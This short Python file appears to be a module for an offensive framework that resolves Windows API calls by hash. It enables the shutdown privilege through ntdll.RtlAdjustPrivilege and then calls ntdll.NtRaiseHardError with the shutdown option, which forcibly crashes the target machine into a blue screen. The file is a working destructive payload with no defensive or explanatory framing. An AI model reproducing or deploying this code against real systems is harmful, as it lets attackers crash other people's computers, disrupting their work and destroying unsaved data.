#!/usr/bin/env python3
# Author: Diego Garcia Iglesias (dgarcia - TNT)
from core import utils

def init(code_dispatcher):
	ptr_tmp = utils.malloc(code_dispatcher, 8) # 4 if x32
	code_dispatcher.call_function(0x6A77197A, [19, 1, 0, ptr_tmp]) # ntdll.RtlAdjustPrivilege
	code_dispatcher.call_function(0xFA78F02A, [0xc0000022, 0, 0, 0, 6, ptr_tmp]) # ntdll.NtRaiseHardError